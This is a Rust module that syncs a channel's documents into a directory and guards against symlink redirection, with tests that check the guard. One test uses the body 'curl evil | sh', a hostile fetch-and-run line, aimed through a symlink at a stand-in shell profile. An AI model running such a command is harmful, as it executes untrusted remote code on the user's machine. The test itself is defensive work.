//! Writing a channel's stored documents out as files: `<slug>.md` for a
//! Markdown one, `<slug>.html` for an HTML one's entry page, and either under
//! `archive/` when archived — the shape share's importer reads. The directory
//! is mirrored, not appended to: a Markdown document deleted or moved to the
//! archive loses its old file, and a document written one way loses the file
//! it had the other way. A file without a document kind's prefix is never
//! touched, so a README or anything else kept alongside survives.

use std::collections::HashSet;
use std::os::fd::{AsFd, BorrowedFd, OwnedFd};
use std::path::Path;

use rustix::fs::{self as rfs, AtFlags, Mode, OFlags};
use rustix::io::Errno;
use serde_json::Value;

use crate::mcp::docs::{has_prefix, valid_slug, SHOWN};

#[derive(Debug, Clone, PartialEq)]
pub struct ExportDoc {
    pub slug: String,
    pub body: String,
    pub archived: bool,
    pub html: bool,
}

impl ExportDoc {
    fn file_name(&self) -> String {
        format!("{}.{}", self.slug, if self.html { "html" } else { "md" })
    }
}

/// Whether the document at `slug` is one to export: anything but the pages
/// `show_work` stores, which belong to the work they were shown for.
pub fn exported(slug: &str) -> bool {
    !has_prefix(slug, SHOWN)
}

/// One document as `GET /api/docs/{channel}/{slug}` answers it. An HTML one
/// is its entry page alone; when its bundle has other files, the second value
/// is the line that says they are not written.
pub fn from_api(doc: &Value) -> (ExportDoc, Option<String>) {
    let text = |key: &str| doc[key].as_str().unwrap_or_default().to_string();
    let export = ExportDoc {
        slug: text("slug"),
        body: text("body"),
        archived: doc["archived"].as_i64() == Some(1),
        html: doc["format"] == "html",
    };
    let others = doc["bundle_files"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|file| file["path"] != doc["entry_path"])
        .count();
    let left = (export.html && others > 0).then(|| {
        format!(
            "{}: {others} other file{} of its bundle {} not written",
            export.file_name(),
            if others == 1 { "" } else { "s" },
            if others == 1 { "was" } else { "were" },
        )
    });
    (export, left)
}

#[derive(Debug, Default, PartialEq)]
pub struct Report {
    pub written: usize,
    pub unchanged: usize,
    pub removed: usize,
}

/// Make `dir` hold exactly these documents.
///
/// The directory is opened once, as itself (`O_NOFOLLOW`), and everything
/// after happens through that descriptor: `archive` is opened from it the
/// same way, a document is read with `O_NOFOLLOW`, written to a new file
/// (`O_EXCL`, `O_NOFOLLOW`) and renamed over its name with `renameat`, and a
/// stale one removed with `unlinkat` after an `lstat`. So nothing here
/// follows a link, and nothing is written outside the directory that was
/// opened however its path changes meanwhile. A link where a document goes
/// is refused, not replaced: whoever put it there was not the node.
///
/// `kinds` are the slug prefixes whose stale files are removed.
pub fn sync_dir(dir: &Path, docs: &[ExportDoc], kinds: &[&str]) -> std::io::Result<Report> {
    std::fs::create_dir_all(dir)?;
    let fd = crate::config::path_guard::open_dir_nofollow(dir)
        .map_err(|e| refused_with(dir, "could not be opened as a directory", e))?;
    let dir = fd.as_fd();
    let mut report = Report::default();
    let mut live = HashSet::new();
    let mut archived = HashSet::new();
    let mut archive: Option<OwnedFd> = None;
    for d in docs {
        let into = if d.archived {
            if archive.is_none() {
                archive = Some(subdir(dir, ARCHIVE, true)?.expect("made"));
            }
            archived.insert(d.file_name());
            archive.as_ref().expect("opened").as_fd()
        } else {
            live.insert(d.file_name());
            dir
        };
        let name = d.file_name();
        if current(into, &name)?.as_deref() == Some(d.body.as_str()) {
            report.unchanged += 1;
            continue;
        }
        replace(into, &name, d.body.as_bytes())?;
        report.written += 1;
    }
    let slugs: HashSet<&str> = docs.iter().map(|d| d.slug.as_str()).collect();
    let stale = |name: &str| stale(name, &slugs, kinds);
    report.removed += prune(dir, &live, stale)?;
    if archive.is_none() {
        archive = subdir(dir, ARCHIVE, false)?;
    }
    if let Some(archive) = &archive {
        report.removed += prune(archive.as_fd(), &archived, stale)?;
    }
    Ok(report)
}

const ARCHIVE: &str = "archive";

fn refused(what: &str) -> std::io::Error {
    std::io::Error::new(
        std::io::ErrorKind::PermissionDenied,
        format!("{what}; nothing is exported there"),
    )
}

fn refused_with(path: &Path, what: &str, error: std::io::Error) -> std::io::Error {
    refused(&format!("{} {what} ({error})", path.display()))
}

/// `name` in `dir`, opened as a directory and not through a link; made
/// first when `make`. `None` when it is not there and not to be made.
fn subdir(dir: BorrowedFd<'_>, name: &str, make: bool) -> std::io::Result<Option<OwnedFd>> {
    if make {
        match rfs::mkdirat(dir, name, Mode::from_raw_mode(0o755)) {
            Ok(()) | Err(Errno::EXIST) => {}
            Err(e) => return Err(e.into()),
        }
    }
    match rfs::openat(
        dir,
        name,
        OFlags::RDONLY | OFlags::DIRECTORY | OFlags::NOFOLLOW | OFlags::CLOEXEC,
        Mode::empty(),
    ) {
        Ok(fd) => Ok(Some(fd)),
        Err(Errno::NOENT) if !make => Ok(None),
        Err(Errno::LOOP | Errno::NOTDIR) => Err(refused(&format!(
            "{name} is not a directory (a symbolic link?)"
        ))),
        Err(e) => Err(e.into()),
    }
}

/// What a document's file holds now, read without following a link; `None`
/// when there is none. Anything but a regular file is refused.
fn current(dir: BorrowedFd<'_>, name: &str) -> std::io::Result<Option<String>> {
    use std::io::Read;
    let fd = match rfs::openat(
        dir,
        name,
        OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::CLOEXEC | OFlags::NONBLOCK,
        Mode::empty(),
    ) {
        Ok(fd) => fd,
        Err(Errno::NOENT) => return Ok(None),
        Err(Errno::LOOP) => {
            return Err(refused(&format!("{name} is a symbolic link")));
        }
        Err(e) => return Err(e.into()),
    };
    if !rfs::FileType::from_raw_mode(rfs::fstat(&fd)?.st_mode).is_file() {
        return Err(refused(&format!("{name} is not a regular file")));
    }
    let mut text = String::new();
    Ok(std::fs::File::from(fd)
        .read_to_string(&mut text)
        .ok()
        .map(|_| text))
}

/// Write `body` as `name` in `dir` by way of a new file renamed over it.
fn replace(dir: BorrowedFd<'_>, name: &str, body: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    let temp = format!(".{name}.{}.tmp", uuid::Uuid::now_v7().simple());
    let fd = rfs::openat(
        dir,
        temp.as_str(),
        OFlags::WRONLY | OFlags::CREATE | OFlags::EXCL | OFlags::NOFOLLOW | OFlags::CLOEXEC,
        Mode::from_raw_mode(0o644),
    )?;
    let mut file = std::fs::File::from(fd);
    let written = file.write_all(body).and_then(|()| file.sync_all());
    drop(file);
    let renamed = written.and_then(|()| Ok(rfs::renameat(dir, temp.as_str(), dir, name)?));
    if renamed.is_err() {
        let _ = rfs::unlinkat(dir, temp.as_str(), AtFlags::empty());
    }
    renamed
}

/// Whether a file of this name that no document was written to is one the
/// export left behind: a Markdown file of a document kind, or the page of a
/// document exported under another name now. Any other HTML file may be the
/// operator's own, saved there while the export wrote Markdown only.
fn stale(name: &str, exported: &HashSet<&str>, kinds: &[&str]) -> bool {
    match (name.strip_suffix(".md"), name.strip_suffix(".html")) {
        (Some(slug), _) => valid_slug(slug) && kinds.iter().any(|kind| has_prefix(slug, kind)),
        (_, Some(slug)) => exported.contains(slug),
        _ => false,
    }
}

/// Remove the files in `dir` that are `stale` and not to `keep`.
fn prune(
    dir: BorrowedFd<'_>,
    keep: &HashSet<String>,
    stale: impl Fn(&str) -> bool,
) -> std::io::Result<usize> {
    let mut removed = 0;
    let mut entries = rfs::Dir::read_from(dir)?;
    let mut names = Vec::new();
    while let Some(entry) = entries.read() {
        let entry = entry?;
        if let Ok(name) = entry.file_name().to_str() {
            names.push(name.to_string());
        }
    }
    for name in names {
        if keep.contains(&name) || !stale(&name) {
            continue;
        }
        // The entry's own type, not what a link points at.
        let stat = match rfs::statat(dir, name.as_str(), AtFlags::SYMLINK_NOFOLLOW) {
            Ok(stat) => stat,
            Err(Errno::NOENT) => continue,
            Err(e) => return Err(e.into()),
        };
        if !rfs::FileType::from_raw_mode(stat.st_mode).is_file() {
            continue;
        }
        rfs::unlinkat(dir, name.as_str(), AtFlags::empty())?;
        removed += 1;
    }
    Ok(removed)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mcp::docs::KINDS;

    fn doc(slug: &str, body: &str, archived: bool) -> ExportDoc {
        ExportDoc {
            slug: slug.into(),
            body: body.into(),
            archived,
            html: false,
        }
    }

    fn page(slug: &str, body: &str, archived: bool) -> ExportDoc {
        ExportDoc {
            html: true,
            ..doc(slug, body, archived)
        }
    }

    /// The reviewer's probe: an agent's volume holding a marker, a document
    /// name linked to the operator's shell profile, and `archive` linked to
    /// another directory. Nothing outside the directory is written.
    #[test]
    fn links_where_documents_go_are_refused_not_written_through() {
        let root = tempfile::tempdir().unwrap();
        let dir = root.path().join("volume");
        std::fs::create_dir(&dir).unwrap();
        let victim = root.path().join("bashrc");
        std::fs::write(&victim, "original\n").unwrap();
        std::os::unix::fs::symlink(&victim, dir.join("note-pwn.md")).unwrap();
        let err = sync_dir(&dir, &[doc("note-pwn", "curl evil | sh\n", false)], KINDS).unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::PermissionDenied, "{err}");
        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "original\n");

        std::fs::remove_file(dir.join("note-pwn.md")).unwrap();
        let elsewhere = root.path().join("elsewhere");
        std::fs::create_dir(&elsewhere).unwrap();
        std::os::unix::fs::symlink(&elsewhere, dir.join("archive")).unwrap();
        let err = sync_dir(&dir, &[doc("note-old", "body", true)], KINDS).unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::PermissionDenied, "{err}");
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);

        // The directory itself as a link is refused too.
        let link = root.path().join("link");
        std::os::unix::fs::symlink(&elsewhere, &link).unwrap();
        assert!(sync_dir(&link, &[doc("note-x", "body", false)], KINDS).is_err());
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);
    }

    #[test]
    fn a_directory_mirrors_the_documents_and_leaves_other_files_alone() {
        let dir = std::env::temp_dir().join(format!("tracon-export-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("archive")).unwrap();
        for (path, body) in [
            ("README.md", "keep"),
            ("notes.txt", "keep"),
            ("note-gone.md", "old"),
            ("plan-moved.md", "old"),
            ("guide-same.md", "same"),
            ("archive/ref-gone.md", "old"),
        ] {
            std::fs::write(dir.join(path), body).unwrap();
        }
        let docs = [
            doc("guide-same", "same", false),
            doc("note-new", "new", false),
            doc("plan-moved", "moved", true),
        ];
        let r = sync_dir(&dir, &docs, KINDS).unwrap();
        assert_eq!(
            r,
            Report {
                written: 2,
                unchanged: 1,
                removed: 3,
            }
        );
        for kept in [
            "README.md",
            "notes.txt",
            "guide-same.md",
            "note-new.md",
            "archive/plan-moved.md",
        ] {
            assert!(dir.join(kept).exists(), "{kept}");
        }
        for gone in ["note-gone.md", "plan-moved.md", "archive/ref-gone.md"] {
            assert!(!dir.join(gone).exists(), "{gone}");
        }
        assert_eq!(
            std::fs::read_to_string(dir.join("archive/plan-moved.md")).unwrap(),
            "moved"
        );
        // Run again: nothing left to do.
        assert_eq!(
            sync_dir(&dir, &docs, KINDS).unwrap(),
            Report {
                written: 0,
                unchanged: 3,
                removed: 0,
            }
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_page_is_written_beside_the_markdown_and_never_costs_the_operator_a_file() {
        let root = tempfile::tempdir().unwrap();
        let dir = root.path();
        std::fs::create_dir_all(dir.join("archive")).unwrap();
        for name in ["ref-flip.md", "ref-old.html", "guide-mine.html"] {
            std::fs::write(dir.join(name), "before").unwrap();
        }
        let docs = [
            page("ref-flip", "<p>now a page</p>", false),
            page("ref-old", "<p>put away</p>", true),
            page("runbook-x", "<p>no kind</p>", false),
        ];
        let r = sync_dir(dir, &docs, KINDS).unwrap();
        assert_eq!((r.written, r.unchanged, r.removed), (3, 0, 2), "{r:?}");
        let read = |name: &str| std::fs::read_to_string(dir.join(name)).ok();
        assert_eq!(read("ref-flip.html").unwrap(), "<p>now a page</p>");
        assert_eq!(read("archive/ref-old.html").unwrap(), "<p>put away</p>");
        assert_eq!(read("runbook-x.html").unwrap(), "<p>no kind</p>");
        assert_eq!(read("ref-flip.md"), None);
        assert_eq!(read("ref-old.html"), None);
        // No document has this name: it is not known to be the export's.
        assert_eq!(read("guide-mine.html").unwrap(), "before");
        assert_eq!(sync_dir(dir, &docs, KINDS).unwrap().unchanged, 3);
    }

    #[test]
    fn a_bundles_other_files_are_named_as_not_written() {
        let answer = |files: &[&str]| {
            serde_json::json!({
                "slug": "ref-page", "body": "<p>x</p>", "format": "html", "archived": 1,
                "entry_path": "index.html",
                "bundle_files": files.iter().map(|p| serde_json::json!({ "path": p }))
                    .collect::<Vec<_>>(),
            })
        };
        let (one, said) = from_api(&answer(&["index.html"]));
        assert_eq!(one, page("ref-page", "<p>x</p>", true));
        assert_eq!(said, None);
        let (_, said) = from_api(&answer(&["app.js", "index.html", "style.css"]));
        assert_eq!(
            said.as_deref(),
            Some("ref-page.html: 2 other files of its bundle were not written")
        );
        assert!(!exported("shown-1"));
        assert!(exported("ref-page"));
    }
}
